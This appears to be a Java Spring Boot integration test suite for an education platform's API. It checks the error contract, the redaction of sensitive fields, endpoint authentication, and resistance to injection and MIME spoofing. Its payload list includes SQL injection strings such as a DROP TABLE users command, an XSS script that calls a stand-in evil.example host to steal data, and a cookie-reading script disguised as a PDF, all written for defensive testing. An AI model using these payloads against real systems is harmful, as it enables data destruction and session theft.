package com.elsaidi.TalebSaidi.quality;

import com.elsaidi.TalebSaidi.catalog.application.AttachmentMagicValidator;
import com.elsaidi.TalebSaidi.common.exception.BusinessException;
import com.elsaidi.TalebSaidi.common.exception.ErrorCode;
import com.elsaidi.TalebSaidi.common.security.RateLimitStore;
import com.elsaidi.TalebSaidi.common.testsupport.Postgres18TestServer;
import com.elsaidi.TalebSaidi.identity.api.LoginRequest;
import com.elsaidi.TalebSaidi.identity.api.UserAccountView;
import com.elsaidi.TalebSaidi.identity.application.PasswordHashService;
import com.elsaidi.TalebSaidi.identity.application.UserLifecycleService;
import com.elsaidi.TalebSaidi.identity.domain.GradeLevel;
import com.elsaidi.TalebSaidi.identity.domain.UserRole;
import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.ObjectMapper;
import org.junit.jupiter.api.AfterAll;
import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.condition.EnabledIf;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.beans.factory.annotation.Qualifier;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.http.HttpMethod;
import org.springframework.http.MediaType;
import org.springframework.jdbc.core.JdbcTemplate;
import org.springframework.test.context.DynamicPropertyRegistry;
import org.springframework.test.context.DynamicPropertySource;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.MvcResult;
import org.springframework.test.web.servlet.setup.MockMvcBuilders;
import org.springframework.web.bind.annotation.RequestMethod;
import org.springframework.web.context.WebApplicationContext;
import org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping;

import java.nio.charset.StandardCharsets;
import java.util.Iterator;
import java.util.List;
import java.util.Locale;
import java.util.Set;
import java.util.UUID;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.springframework.security.test.web.servlet.setup.SecurityMockMvcConfigurers.springSecurity;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.request;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.header;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.jsonPath;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

/**
 * API Contract, Secret Redaction, Injection Resistance & Endpoint Auth Matrix Suite (QA-008).
 *
 * <p>Verifies:
 * <ol>
 *   <li>Unified error contract ({@code code}, {@code message}, {@code X-Correlation-Id}) with zero stack-trace or SQL leakage.</li>
 *   <li>Recursive JSON field scanner proving sensitive fields ({@code passwordHash}, {@code tokenHash}, {@code codeHash}, {@code fingerprintHash}, {@code activeSessionId}) never leak in API payloads.</li>
 *   <li>SQL/JPQL injection, XSS payload handling, and MIME magic-byte spoofing rejection ({@code AttachmentMagicValidator}).</li>
 *   <li>Global Spring MVC endpoint guard proving every protected route under {@code /api/v1/student/**}, {@code /api/v1/teacher/**}, {@code /api/v1/admin/**}, {@code /api/v1/support/**}, and {@code /api/v1/notifications/**} rejects unauthenticated callers with 401.</li>
 * </ol></p>
 */
@SpringBootTest
@EnabledIf("isPostgres18Available")
@DisplayName("QA-008: API Contract, Secret Non-Leakage, Injection/MIME Hardening & Global Auth Matrix Suite")
class ApiContractAndSecurityHardeningIntegrationTest {

    private static Postgres18TestServer postgres;

    private static final Set<String> FORBIDDEN_SENSITIVE_JSON_KEYS = Set.of(
            "password",
            "passwordHash",
            "password_hash",
            "tokenHash",
            "token_hash",
            "codeHash",
            "code_hash",
            "fingerprintHash",
            "fingerprint_hash",
            "activeSessionId",
            "active_session_id"
    );

    @Autowired private WebApplicationContext webApplicationContext;
    @Autowired @Qualifier("requestMappingHandlerMapping") private RequestMappingHandlerMapping handlerMapping;
    @Autowired private UserLifecycleService userLifecycleService;
    @Autowired private PasswordHashService passwordHashService;
    @Autowired private RateLimitStore rateLimitStore;
    @Autowired private AttachmentMagicValidator attachmentMagicValidator;
    @Autowired private JdbcTemplate jdbcTemplate;

    private MockMvc mockMvc;
    private final ObjectMapper objectMapper = new ObjectMapper();

    static boolean isPostgres18Available() {
        return Postgres18TestServer.isAvailable();
    }

    @BeforeAll
    static void startPostgres() {
        postgres = Postgres18TestServer.start();
    }

    @AfterAll
    static void stopPostgres() {
        if (postgres != null) {
            postgres.close();
        }
    }

    @DynamicPropertySource
    static void configureDatasource(DynamicPropertyRegistry registry) {
        if (postgres != null) {
            registry.add("spring.datasource.url", postgres::getJdbcUrl);
            registry.add("spring.datasource.username", postgres::getUsername);
            registry.add("spring.datasource.password", postgres::getPassword);
        }
    }

    @BeforeEach
    void setUp() {
        rateLimitStore.resetLocalCounters();
        mockMvc = MockMvcBuilders.webAppContextSetup(webApplicationContext)
                .apply(springSecurity())
                .build();
    }

    @Test
    @DisplayName("QA-008: Unified error responses return stable error codes, X-Correlation-Id, and zero stack traces or SQL internals")
    void unifiedErrorContractAndZeroStackTraceLeakage() throws Exception {
        // 1. 400 Validation Error
        MvcResult badReq = mockMvc.perform(post("/api/v1/auth/login")
                        .header("X-Correlation-Id", "qa008-corr-400")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{\"phone\":\"\",\"password\":\"\"}"))
                .andExpect(status().isBadRequest())
                .andExpect(header().string("X-Correlation-Id", "qa008-corr-400"))
                .andExpect(jsonPath("$.status").value(400))
                .andExpect(jsonPath("$.code").isNotEmpty())
                .andExpect(jsonPath("$.message").isNotEmpty())
                .andReturn();
        assertNoInternalLeakage(badReq.getResponse().getContentAsString());

        // 2. 401 Unauthenticated Error
        MvcResult unauth = mockMvc.perform(get("/api/v1/auth/me"))
                .andExpect(status().isUnauthorized())
                .andExpect(header().exists("X-Correlation-Id"))
                .andReturn();
        assertNoInternalLeakage(unauth.getResponse().getContentAsString());

        // 3. 404 Not Found Error
        MvcResult notFound = mockMvc.perform(get("/api/v1/courses/" + UUID.randomUUID()))
                .andExpect(status().isNotFound())
                .andExpect(jsonPath("$.status").value(404))
                .andExpect(jsonPath("$.code").isNotEmpty())
                .andReturn();
        assertNoInternalLeakage(notFound.getResponse().getContentAsString());

        // 4. DEF-005 Regression: Missing required query parameter on public stream endpoint returns clean 400 GEN-002 (never 500)
        MvcResult missingParam = mockMvc.perform(get("/api/v1/public/media/videos/nonexistent-guid/stream")
                        .header("X-Correlation-Id", "qa008-missing-param-400"))
                .andExpect(status().isBadRequest())
                .andExpect(header().string("X-Correlation-Id", "qa008-missing-param-400"))
                .andExpect(jsonPath("$.status").value(400))
                .andExpect(jsonPath("$.code").value("GEN-002"))
                .andReturn();
        assertNoInternalLeakage(missingParam.getResponse().getContentAsString());
    }

    @Test
    @DisplayName("QA-008: Recursive JSON scanner proves sensitive credential/session hashes NEVER appear in auth, support, or admin responses")
    void recursiveJsonScanner_neverLeaksSensitiveFields() throws Exception {
        String run = String.format(Locale.ROOT, "%05d", Math.abs(UUID.randomUUID().hashCode() % 80000) + 10000);
        String pass = "SecScan#2026";
        String hash = passwordHashService.hash(pass);

        userLifecycleService.createAccount("0106" + run + "01", "qa8-adm-" + run + "@test.com", hash, "Admin", UserRole.SUPER_ADMIN, true);
        String adminToken = login("0106" + run + "01", pass);

        userLifecycleService.createAccount("0106" + run + "02", "qa8-sup-" + run + "@test.com", hash, "Support", UserRole.SUPPORT, true);
        String supportToken = login("0106" + run + "02", pass);

        UserAccountView student = userLifecycleService.createStudentAccount("0116" + run + "03", "qa8-s-" + run + "@test.com", hash, "طالب فحص أمني", GradeLevel.SEC_3, "قنا", null, true);
        String studentToken = login("0116" + run + "03", pass);

        String[] responsesToScan = {
                mockMvc.perform(get("/api/v1/auth/me").header("Authorization", "Bearer " + studentToken))
                        .andExpect(status().isOk()).andReturn().getResponse().getContentAsString(),
                mockMvc.perform(get("/api/v1/support/students/" + student.id() + "?reason=Security+Contract+Audit")
                                .header("Authorization", "Bearer " + supportToken))
                        .andExpect(status().isOk()).andReturn().getResponse().getContentAsString(),
                mockMvc.perform(get("/api/v1/support/students/" + student.id() + "/session?reason=Security+Contract+Audit")
                                .header("Authorization", "Bearer " + supportToken))
                        .andExpect(status().isOk()).andReturn().getResponse().getContentAsString(),
                mockMvc.perform(get("/api/v1/admin/audit-logs")
                                .header("Authorization", "Bearer " + adminToken))
                        .andExpect(status().isOk()).andReturn().getResponse().getContentAsString()
        };

        for (String jsonStr : responsesToScan) {
            JsonNode root = objectMapper.readTree(jsonStr);
            assertNoForbiddenKeysRecursively(root, "$");
            assertThat(jsonStr).doesNotContain("$2a$12$").doesNotContain(pass);
        }
    }

    @Test
    @DisplayName("QA-008: SQL/JPQL injection payloads execute safely as literal parameters, and MIME-spoofed executable/XSS uploads are rejected")
    void sqlInjectionPayloadsAndMimeSpoofedUploads_safelyNeutralized() throws Exception {
        String run = String.format(Locale.ROOT, "%05d", Math.abs(UUID.randomUUID().hashCode() % 80000) + 10000);
        String pass = "SecInj#2026";
        userLifecycleService.createAccount("0126" + run + "01", null, passwordHashService.hash(pass), "Support", UserRole.SUPPORT, true);
        String supportToken = login("0126" + run + "01", pass);

        List<String> maliciousPayloads = List.of(
                "' OR '1'='1' --",
                "'; DROP TABLE users; --",
                "\" OR 1=1 /*",
                "<script>fetch('https://evil.example/steal')</script>"
        );

        for (String payload : maliciousPayloads) {
            mockMvc.perform(get("/api/v1/courses").queryParam("q", payload))
                    .andExpect(status().isOk())
                    .andExpect(jsonPath("$.success").value(true));

            mockMvc.perform(get("/api/v1/support/students/search")
                            .header("Authorization", "Bearer " + supportToken)
                            .queryParam("query", payload)
                            .queryParam("reason", "Testing SQLi defense"))
                    .andExpect(status().isOk())
                    .andExpect(jsonPath("$.success").value(true));
        }

        // Verify users table is completely unharmed
        Integer usersCount = jdbcTemplate.queryForObject("SELECT COUNT(*) FROM users", Integer.class);
        assertThat(usersCount).isGreaterThan(0);

        // Verify MIME-spoofed HTML/XSS disguised as application/pdf and MZ Windows EXE disguised as image/png are rejected!
        byte[] xssDisguisedAsPdf = "<html><script>alert(document.cookie)</script></html>".getBytes(StandardCharsets.UTF_8);
        assertThatThrownBy(() -> attachmentMagicValidator.validateMagicBytes(xssDisguisedAsPdf, "application/pdf"))
                .isInstanceOf(BusinessException.class)
                .extracting(ex -> ((BusinessException) ex).getErrorCode())
                .isEqualTo(ErrorCode.ATTACHMENT_MIME_SPOOFED);

        byte[] exeDisguisedAsPng = new byte[]{0x4D, 0x5A, (byte) 0x90, 0x00, 0x03, 0x00, 0x00, 0x00, 0x04, 0x00};
        assertThatThrownBy(() -> attachmentMagicValidator.validateMagicBytes(exeDisguisedAsPng, "image/png"))
                .isInstanceOf(BusinessException.class)
                .extracting(ex -> ((BusinessException) ex).getErrorCode())
                .isEqualTo(ErrorCode.ATTACHMENT_MIME_SPOOFED);
    }

    @Test
    @DisplayName("QA-008: Dynamic Spring MVC Auth Matrix proves EVERY protected portal endpoint rejects unauthenticated callers with 401")
    void everyProtectedPortalEndpoint_rejectsUnauthenticatedRequestsWith401() throws Exception {
        List<String> protectedPrefixes = List.of(
                "/api/v1/student/",
                "/api/v1/teacher/",
                "/api/v1/admin/",
                "/api/v1/support/",
                "/api/v1/notifications"
        );

        int verifiedCount = 0;
        for (var entry : handlerMapping.getHandlerMethods().entrySet()) {
            Set<String> patterns = entry.getKey().getPatternValues();
            Set<RequestMethod> methods = entry.getKey().getMethodsCondition().getMethods();
            for (String pattern : patterns) {
                boolean isProtected = protectedPrefixes.stream().anyMatch(pattern::startsWith);
                if (!isProtected) {
                    continue;
                }
                String concretePath = pattern.replaceAll("\\{[^/]+}", "00000000-0000-0000-0000-000000000001");
                for (RequestMethod rm : methods) {
                    MvcResult res = mockMvc.perform(request(HttpMethod.valueOf(rm.name()), concretePath)
                                    .contentType(MediaType.APPLICATION_JSON)
                                    .content("{}"))
                            .andReturn();
                    assertThat(res.getResponse().getStatus())
                            .as("Unauthenticated %s %s MUST return 401 Unauthorized", rm.name(), pattern)
                            .isEqualTo(401);
                    verifiedCount++;
                }
            }
        }
        assertThat(verifiedCount).isGreaterThan(120);
    }

    private void assertNoForbiddenKeysRecursively(JsonNode node, String path) {
        if (node == null) {
            return;
        }
        if (node.isObject()) {
            Iterator<String> fieldNames = node.fieldNames();
            while (fieldNames.hasNext()) {
                String key = fieldNames.next();
                assertThat(FORBIDDEN_SENSITIVE_JSON_KEYS)
                        .as("Sensitive field '%s' MUST NEVER appear at %s", key, path)
                        .doesNotContain(key);
                assertNoForbiddenKeysRecursively(node.get(key), path + "." + key);
            }
        } else if (node.isArray()) {
            for (int i = 0; i < node.size(); i++) {
                assertNoForbiddenKeysRecursively(node.get(i), path + "[" + i + "]");
            }
        }
    }

    private void assertNoInternalLeakage(String body) {
        assertThat(body)
                .doesNotContain("org.springframework")
                .doesNotContain("java.lang.")
                .doesNotContain("java.sql.")
                .doesNotContain("PSQLException")
                .doesNotContain("StackTrace");
    }

    private String login(String phone, String password) throws Exception {
        MvcResult res = mockMvc.perform(post("/api/v1/auth/login")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content(objectMapper.writeValueAsString(new LoginRequest(phone, password))))
                .andExpect(status().isOk()).andReturn();
        return objectMapper.readTree(res.getResponse().getContentAsString()).at("/data/accessToken/accessToken").asText();
    }
}
